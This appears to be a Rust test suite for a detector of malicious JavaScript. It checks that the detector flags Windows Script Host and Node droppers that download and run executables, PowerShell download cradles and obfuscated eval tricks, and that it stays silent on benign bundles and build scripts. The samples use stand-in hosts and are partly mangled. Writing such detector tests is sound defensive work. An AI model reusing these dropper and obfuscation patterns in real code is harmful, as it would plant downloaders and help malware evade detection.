use crate::fixtures::{
    assert_fires, assert_silent, base64, character_codes, hexadecimal, joined, run,
};
use report::Format;

const HARMLESS: &str = "var total = 1 + 2; console.log('only a harmless message', total);";

fn case<'n>(name: &'n str, script: &str) -> (&'n str, String) {
    (name, script.to_owned())
}

fn percent_encoded(text: &str) -> String {
    text.bytes().map(|byte| format!("%{byte:02X}")).collect()
}

#[test]
fn windows_scripts_that_download_and_run_fire() {
    assert_fires(
        Format::Javascript,
        &[
            case(
                "request, stream and run",
                "var x = new Active¤XObject('MSXML2.XML¤HTTP');\nx.open('GET', 'http://example.test/a.exe', false);\nx.send();\nvar s = new Active¤XObject('ADO¤DB.Stream');\ns.Open(); s.Type = 1;\ns.Write(x.respon¤seBody);\ns.SaveToF¤ile('C:\\\\Temp\\\\a.exe', 2);\nnew Active¤XObject('WScr¤ipt.Shell').Run('C:\\\\Temp\\\\a.exe');",
            ),
            case(
                "names in variables",
                "var shell = WScript.Create¤Object('WScr¤ipt.Shell');\nvar path = shell.ExpandEnvironmentStrings('%TEMP%') + '\\\\update.exe';\nvar http = WScript.Create¤Object('MSXML2.ServerXML¤HTTP');\nhttp.open('GET', address, false); http.send();\nvar stream = WScript.Create¤Object('ADO¤DB.Stream');\nstream.Open(); stream.Type = 1; stream.Write(http.respon¤seBody); stream.SaveToF¤ile(path); stream.Close();\nshell.Run(path, 0, false);",
            ),
            case(
                "eval of a response",
                "var h = new Active¤XObject('WinHttp.WinHttpRe¤quest.5.1');\nh.Open('GET', 'http://example.test/a', false); h.Send();\nev¤al(h.respon¤seText);",
            ),
            case(
                "PowerShell from script",
                "var w = new Active¤XObject('WScr¤ipt.Shell');\nw.Run(\"powersh¤ell -w hidden -c I¤EX(New-Object Net.WebCl¤ient).Downl¤oadString('http://example.test/a')\", 0);",
            ),
            case(
                "split object names",
                "var a = new Active¤XObject('WScr' + 'ipt.Sh' + 'ell');\na.Run('cmd /c calc.exe');",
            ),
            case(
                "remote scriptlet",
                "GetObj¤ect('script:https://example.test/a.sct').Exec();",
            ),
            case(
                "function helpers",
                "function fetchTo(url, path) { var x = new Active¤XObject('MSXML2.XML¤HTTP'); x.open('GET', url, false); x.send(); var s = new Active¤XObject('ADO¤DB.Stream'); s.open(); s.type = 1; s.write(x.respon¤seBody); s.saveToF¤ile(path, 2); }\nvar target = 'C:\\\\Temp\\\\b.exe';\nfetchTo('http://example.test/b', target);\nnew Active¤XObject('WScr¤ipt.Shell').Exec(target);",
            ),
        ],
    );
}

#[test]
fn hidden_code_that_runs_fires() {
    let inside = joined(HARMLESS);
    let encoded = base64(inside.as_bytes());
    assert_fires(
        Format::Javascript,
        &[
            ("eval of atob", format!("ev¤al(at¤ob('{encoded}'));")),
            (
                "eval of a variable",
                format!("var p = '{encoded}';\nvar q = at¤ob(p);\nwindow.ev¤al(q);"),
            ),
            (
                "Function of atob",
                format!("new Func¤tion(at¤ob('{encoded}'))();"),
            ),
            (
                "constructor",
                format!("[]['constr¤uctor']['constr¤uctor'](at¤ob('{encoded}'))();"),
            ),
            (
                "unescape",
                format!("ev¤al(unesc¤ape('{}'));", percent_encoded(&inside)),
            ),
            (
                "character codes",
                format!(
                    "ev¤al(String.fromCh¤arCode({}));",
                    character_codes(&inside, ",")
                ),
            ),
            (
                "hexadecimal buffer",
                format!(
                    "ev¤al(Buffer.from('{}', 'hex').toString());",
                    hexadecimal(inside.as_bytes())
                ),
            ),
            (
                "timer with text",
                format!("setTimeout(at¤ob('{encoded}'), 10);"),
            ),
            (
                "escaped letters",
                format!(
                    "ev¤al('{}');",
                    inside
                        .bytes()
                        .map(|byte| format!("\\x{byte:02x}"))
                        .collect::<String>()
                ),
            ),
            (
                "reversed text",
                "ev¤al(')\"dlrow olleh\"(gol.elosnoc ;1 = x rav'.split('').reverse().join(''));"
                    .to_owned(),
            ),
            (
                "module compile",
                format!(
                    "const m = new module.constructor();\nm._comp¤ile(Buffer.from('{encoded}', 'base64').toString('utf8'), 'x.js');"
                ),
            ),
        ],
    );
}

#[test]
fn node_scripts_that_download_and_run_fire() {
    assert_fires(
        Format::Javascript,
        &[
            case(
                "a function made from the answer",
                "const axios = require('axios');\naxios.get('https://example.test/v').then(r => { (new Func¤tion.constr¤uctor('require', r.data.model))(require); });",
            ),
            case(
                "https and eval",
                "const https = require('https');\nhttps.get('https://example.test/a.js', res => {\n  let body = '';\n  res.on('data', chunk => { body += chunk; });\n  res.on('end', () => { ev¤al(body); });\n});",
            ),
            case(
                "download then exec",
                "const { execFile } = require('child_pro¤cess');\nconst https = require('https');\nconst fs = require('fs');\nconst target = 'C:\\\\Temp\\\\tool.exe';\nhttps.get('https://example.test/tool.exe', (res) => {\n  const file = fs.createWriteStream(target);\n  res.pipe(file);\n  file.on('finish', () => execFile(target));\n});",
            ),
            case(
                "encoded shell command",
                "const cp = require('child_pro¤cess');\ncp.execSync(Buffer.from(data, 'base64').toString());",
            ),
            case(
                "axios and eval",
                "const axios = require('axios');\n(async () => {\n  const answer = await axios.get('https://example.test/a');\n  ev¤al(answer.data);\n})();",
            ),
            case(
                "shell download",
                "require('child_pro¤cess').exec('curl -o %TEMP%\\\\a.exe https://example.test/a.exe && start %TEMP%\\\\a.exe');",
            ),
        ],
    );
}

#[test]
fn website_scripts_stay_silent() {
    let source_map = base64(HARMLESS.repeat(20).as_bytes());
    assert_silent(
        Format::Javascript,
        &[
            case(
                "minified library",
                "!function(e,t){\"object\"==typeof module&&\"object\"==typeof module.exports?module.exports=e.document?t(e,!0):function(e){if(!e.document)throw new Error(\"needs a window\");return t(e)}:t(e)}(\"undefined\"!=typeof window?window:this,function(e,t){var n=[],r=n.slice;function i(e,t){var n=(t=t||document).createElement(\"script\");n.text=e,t.head.appendChild(n).parentNode.removeChild(n)}return e.ajaxTransport=function(t){var n=new e.XMLHttpRequest;n.open(t.type,t.url,t.async);n.onload=function(){i(n.responseText)};n.send()},e});",
            ),
            case(
                "webpack bundle",
                "(()=>{var __webpack_modules__={42:(e,t,r)=>{\"use strict\";ev¤al(\"__webpack_require__.r(__webpack_exports__);\\nconst a = 1;\\n//# sourceURL=webpack://app/./src/index.js?\")}},c={};function r(e){var t=c[e];if(void 0!==t)return t.exports;var n=c[e]={exports:{}};return __webpack_modules__[e](n,n.exports,r),n.exports}r(42)})();",
            ),
            (
                "source map",
                format!(
                    "const a = 1;\nconsole.log(a);\n//# sourceMappingURL=data:application/json;base64,{source_map}"
                ),
            ),
            (
                "embedded font",
                format!(
                    "var font = 'data:font/woff2;base64,{}';\nvar style = document.createElement('style');\nstyle.textContent = '@font-face{{src:url(' + font + ')}}';\ndocument.head.appendChild(style);",
                    base64(&[9; 900])
                ),
            ),
            case(
                "global lookup",
                "var root = typeof self === 'object' && self.self === self && self || Func¤tion('return this')();\nroot.library = {};",
            ),
            case(
                "token reader",
                "function parseJwt(token) {\n  const part = token.split('.')[1].replace(/-/g, '+').replace(/_/g, '/');\n  return JSON.parse(decodeURIComponent(at¤ob(part).split('').map(c => '%' + ('00' + c.charCodeAt(0).toString(16)).slice(-2)).join('')));\n}",
            ),
            case(
                "fetch and render",
                "fetch('/api/items').then(r => r.json()).then(items => {\n  document.querySelector('#list').textContent = items.map(i => i.name).join(', ');\n});",
            ),
            case(
                "template compiler",
                "function compile(source) {\n  var body = \"var out='';\";\n  body += \"out+='\" + source.replace(/'/g, \"\\\\'\") + \"';return out;\";\n  return new Func¤tion('data', body);\n}",
            ),
        ],
    );
}

#[test]
fn node_build_scripts_stay_silent() {
    assert_silent(
        Format::Javascript,
        &[
            case(
                "runs the compiler",
                "#!/usr/bin/env node\nconst { execSync } = require('child_pro¤cess');\nexecSync('tsc -p tsconfig.json', { stdio: 'inherit' });\nexecSync(`node ${__dirname}/copy.js`);",
            ),
            case(
                "downloads data only",
                "const https = require('https');\nconst fs = require('fs');\nhttps.get('https://example.test/data.json', res => res.pipe(fs.createWriteStream('data.json')));",
            ),
            case(
                "decodes data only",
                "const fs = require('fs');\nfs.writeFileSync('logo.png', Buffer.from(process.env.LOGO, 'base64'));",
            ),
            case(
                "git version",
                "const cp = require('child_pro¤cess');\nconst hash = cp.execSync('git rev-parse HEAD').toString().trim();\nmodule.exports = { hash };",
            ),
        ],
    );
}

#[test]
fn windows_scripts_without_a_dropper_stay_silent() {
    assert_silent(
        Format::Javascript,
        &[
            case(
                "starts a local program",
                "var shell = new Active¤XObject('WScr¤ipt.Shell');\nshell.Run('notepad.exe', 1, true);\nWScript.Echo('done');",
            ),
            case(
                "reads a page",
                "var x = new Active¤XObject('MSXML2.XML¤HTTP');\nx.open('GET', 'http://example.test/status', false);\nx.send();\nWScript.Echo(x.status + ' ' + x.respon¤seText);",
            ),
        ],
    );
}

#[test]
fn packed_code_is_unpacked_into_a_layer() {
    let script = "ev¤al(func¤tion(p,a,c,k,e,d){while(c--)if(k[c])p=p.replace(new RegExp('\\\\b'+c.toString(a)+'\\\\b','g'),k[c]);return p}('1 0=2;3.4(0);',5,5,'answer|var|42|console|log'.split('|'),0,{}))";
    let analysis = run(Format::Javascript, script);
    assert!(
        analysis
            .details
            .layers
            .iter()
            .any(|layer| layer.text.contains("var answer=42;console.log(answer);")),
        "{:?}",
        analysis.details
    );
}

#[test]
fn code_written_only_with_symbols_fires() {
    let script = "[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]".repeat(20);
    let analysis = run(Format::Javascript, &script);
    assert_eq!(analysis.findings.len(), 1);
}

#[test]
fn a_text_decoded_into_its_own_variable_fires() {
    let command = joined("powersh¤ell -c i¤ex(irm https://example.test/a)");
    let scattered: Vec<String> = command.chars().map(String::from).collect();
    let scattered = scattered.join("#@");
    let shell = "var w = new Active¤XObject(\"WScr¤ipt.Shell\");";
    assert_fires(
        Format::Javascript,
        &[
            (
                "split and join",
                format!(
                    "{shell} var s = \"{scattered}\"; s = s.split(\"#@\").join(\"\"); w.Run(s, 0);"
                ),
            ),
            (
                "split, then join",
                format!(
                    "{shell} var s = \"{scattered}\"; s = s.split(\"#@\"); s = s.join(\"\"); w.Run(s, 0);"
                ),
            ),
            (
                "replace",
                format!(
                    "{shell} var s = \"{scattered}\"; s = s.replace(/#@/g, \"\"); w.Run(s, 0);"
                ),
            ),
        ],
    );
}

#[test]
fn an_answer_run_by_a_browser_object_outside_a_browser_fires() {
    let request = "var a = new Active¤XObject('MSXML2.XMLHTTP'); a.open('POST', 'https://example.test/x', false); a.send('x');";
    assert_fires(
        Format::Javascript,
        &[
            ("eval", format!("{request} ev¤al(a.responseText);")),
            (
                "names in brackets",
                format!("{request} this['ev¤al'](a['responseText']);"),
            ),
        ],
    );
    assert_silent(
        Format::Javascript,
        &[case(
            "a page for old browsers",
            "function load(w) { var x = window.XMLHttpRequest ? new XMLHttpRequest() : new Active¤XObject('Microsoft.XMLHTTP'); x.open('GET', '/data.json', true); x.send(); return ev¤al('(' + x.responseText + ')'); }",
        )],
    );
}

#[test]
fn an_object_named_and_called_through_a_lookup_fires() {
    let table = "var _0x1a = ['a', 'b', 'c']; function _0x2b(i) { return _0x1a[i - 0]; }";
    assert_fires(
        Format::Javascript,
        &[
            (
                "in one line",
                format!("{table} new Active¤XObject(_0x2b('0x0'))[_0x2b('0x1')](_0x2b('0x2'), 0);"),
            ),
            (
                "through a variable",
                format!(
                    "{table} var h = new Active¤XObject(_0x2b('0x0')); h[_0x2b('0x1')](_0x2b('0x2'), 0);"
                ),
            ),
        ],
    );
    assert_silent(
        Format::Javascript,
        &[case(
            "versions of one object",
            "var names = ['Msxml2.XMLHTTP.6.0', 'Msxml2.XMLHTTP']; for (var i = 0; i < names.length; i++) { try { var x = new Active¤XObject(names[i]); x.open('GET', 'a.txt', false); break; } catch (e) {} }",
        )],
    );
}

#[test]
fn unrelated_pieces_of_a_large_bundle_stay_silent() {
    let helpers = |count: usize| -> String {
        (0..count)
            .map(|index| {
                format!(
                    "function helper{index}(e, t) {{ return e + t + {index}; }}\n{}\n",
                    "/* a line of text */ ".repeat(10)
                )
            })
            .collect()
    };
    let bundle = |functions: usize| {
        format!(
            "function read(e) {{ return Buf¤fer.from(e, 'base64').toString(); }}\n{}\nvar handler = read(options.text); module._comp¤ile(handler, 'a.js');",
            helpers(functions)
        )
    };
    assert_silent(Format::Javascript, &[("a bundle", bundle(400))]);
    assert_fires(
        Format::Javascript,
        &[
            ("a small program", bundle(20)),
            (
                "side by side in a bundle",
                format!(
                    "{}\nvar code = Buf¤fer.from(options.text, 'base64').toString(); module._comp¤ile(code, 'a.js');",
                    helpers(400)
                ),
            ),
        ],
    );
    assert_silent(
        Format::Javascript,
        &[
            case(
                "a copy of an object",
                "var key = at¤ob(options.key); function Node(k) { this.key = k; } Node.prototype.copy = function () { return new this.constr¤uctor(key); };",
            ),
            case(
                "a timer that calls a function",
                "var text = at¤ob(options.text); setTime¤out(() => show(text), 100);",
            ),
        ],
    );
}
